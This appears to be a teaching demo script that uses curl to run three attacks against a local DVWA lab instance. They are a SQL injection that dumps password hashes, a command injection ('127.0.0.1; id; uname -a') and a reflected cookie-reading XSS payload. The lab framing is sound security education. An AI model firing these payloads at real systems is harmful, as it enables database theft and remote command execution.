#!/usr/bin/env bash
# Automated demonstration of three DVWA attack surfaces against the
# DVWA pod running inside the kind cluster:
#   1. SQL Injection            (dvwa docs: "SQL Injection", low security)
#   2. Command Injection        (dvwa docs: "Command Injection", low security)
#   3. Reflected XSS            (dvwa docs: "Reflected XSS", low security)
#
# Everything is plain curl against 127.0.0.1:30080 (the cluster NodePort),
# so the whole demo runs from a terminal and can be replayed live.
#
# Usage: ./demo/attacks.sh            (BASE=http://127.0.0.1:30080 by default)
set -uo pipefail

BASE="${BASE:-http://127.0.0.1:30080}"
JAR="$(mktemp)"
EVIDENCE="demo/evidence"
mkdir -p "$EVIDENCE"
trap 'rm -f "$JAR"' EXIT
# Keep a plain-text copy of this run next to the raw responses.
exec > >(tee "$EVIDENCE/run-output.txt") 2>&1

# ---- helpers ---------------------------------------------------------------
# DVWA puts a CSRF token in every form: name='user_token' value='<hex>'
token_from() { grep -oE "name='user_token' value='[a-f0-9]+'" | head -1 | sed -E "s/.*value='([a-f0-9]+)'.*/\1/"; }

# Turn the HTML response into readable text (strip tags/entities).
strip() {
  sed -E -e 's/<br ?\/?>/\n/gi' -e 's/<\/?[a-zA-Z][^>]*>//g' \
    | sed -E -e 's/&lt;/</g' -e 's/&gt;/>/g' -e 's/&quot;/"/g' -e "s/&#0?39;/'/g" -e 's/&amp;/\&/g'
}

# Pull the <pre> block that DVWA prints the vulnerable query result into,
# newlines kept so multi-record output stays readable.
pre_block() {
  perl -0777 -ne 'while (/<pre[^>]*>(.*?)<\/pre>/gs) { print "$1\n" }' \
    | strip \
    | sed -E 's/^[[:space:]]+//' \
    | sed '/^[[:space:]]*$/d'
}

ok()   { printf '\n\033[1;36m%s\033[0m\n' "$*"; }
note() { printf '      %s\n' "$*"; }

# ---- 0. log in and drop every module to "low" ------------------------------
ok "[0] Authenticate as admin / password and set security level = low"
T="$(curl -fsS -c "$JAR" "$BASE/login.php" | token_from)"
[ -n "${T:-}" ] || { echo "FATAL: cannot read login token from $BASE/login.php"; exit 1; }

curl -fsS -b "$JAR" -c "$JAR" -o /dev/null "$BASE/login.php" \
  --data-urlencode "username=admin" \
  --data-urlencode "password=password" \
  --data-urlencode "Login=Login" \
  --data-urlencode "user_token=$T"

if curl -fsS -b "$JAR" "$BASE/index.php" | grep -q "logout.php"; then
  note "session valid (logout link present on index.php)"
else
  echo "FATAL: login failed"; exit 1
fi

T="$(curl -fsS -b "$JAR" -c "$JAR" "$BASE/security.php" | token_from)"
curl -fsS -b "$JAR" -c "$JAR" -o /dev/null "$BASE/security.php" \
  --data-urlencode "security=low" \
  --data-urlencode "seclevel=submit" \
  --data-urlencode "user_token=$T"
note "all modules now run at the 'low' security level"

# ---- 1. SQL Injection ------------------------------------------------------
ok "[1] ATTACK: SQL Injection  ->  dump every username and password hash"
PAYLOAD="1' UNION SELECT user, password FROM users #"
note "payload: $PAYLOAD"
note "server query becomes: SELECT first_name, last_name FROM users WHERE user_id = '\$id'"
{
  curl -fsS -b "$JAR" -G "$BASE/vulnerabilities/sqli/" \
    --data-urlencode "id=$PAYLOAD" \
    --data-urlencode "Submit=Submit"
} > "$EVIDENCE/1-sqli.html"
pre_block < "$EVIDENCE/1-sqli.html" | head -12 | grep -vE "^ID: " | sed 's/^/      /'
note "impact: full user table (MD5 hashes) leaked through one input field"

# ---- 2. Command Injection --------------------------------------------------
ok "[2] ATTACK: Command Injection  ->  run 'id' inside the dvwa container"
PAYLOAD2="127.0.0.1; id; uname -a"
note "payload: $PAYLOAD2"
note "server runs: ping -c 4 \$target, so the ';' starts a second command"
{
  curl -fsS -b "$JAR" -c "$JAR" -X POST "$BASE/vulnerabilities/exec/" \
    --data-urlencode "ip=$PAYLOAD2" \
    --data-urlencode "Submit=Submit"
} > "$EVIDENCE/2-command-injection.html"
pre_block < "$EVIDENCE/2-command-injection.html" | grep -vE "^ID: " | head -12 | sed 's/^/      /'
note "impact: remote command execution with the web server's uid inside the pod"

# ---- 3. Reflected XSS ------------------------------------------------------
ok "[3] ATTACK: Reflected XSS  ->  inject a script into the response"
XSS='<script>alert(document.cookie)</script>'
note "payload: $XSS  (URL-encoded in the request)"
{
  curl -fsS -b "$JAR" -G "$BASE/vulnerabilities/xss_r/" \
    --data-urlencode "name=$XSS" \
    --data-urlencode "Submit=Submit"
} > "$EVIDENCE/3-xss.html"
if grep -qF '<script>alert(document.cookie)</script>' "$EVIDENCE/3-xss.html"; then
  note "payload came back unescaped inside the HTML body:"
  grep -oE "Hello <script>alert\(document.cookie\)</script>" "$EVIDENCE/3-xss.html" | head -1 | sed 's/^/      /'
  note "impact: any JavaScript runs in the victim's browser; the cookie is readable by script"
else
  note "payload was escaped or filtered - check the security level"
fi

ok "Done. Raw responses saved in $EVIDENCE/"
echo
echo "Manual browser demo: $BASE  ->  login admin/password  ->  DVWA Security: low"
echo "  SQL Injection      /vulnerabilities/sqli/   id = 1' UNION SELECT user,password FROM users #"
echo "  Command Injection  /vulnerabilities/exec/   ip = 127.0.0.1; id; uname -a"
echo "  Reflected XSS      /vulnerabilities/xss_r/  name = <script>alert(document.cookie)</script>"
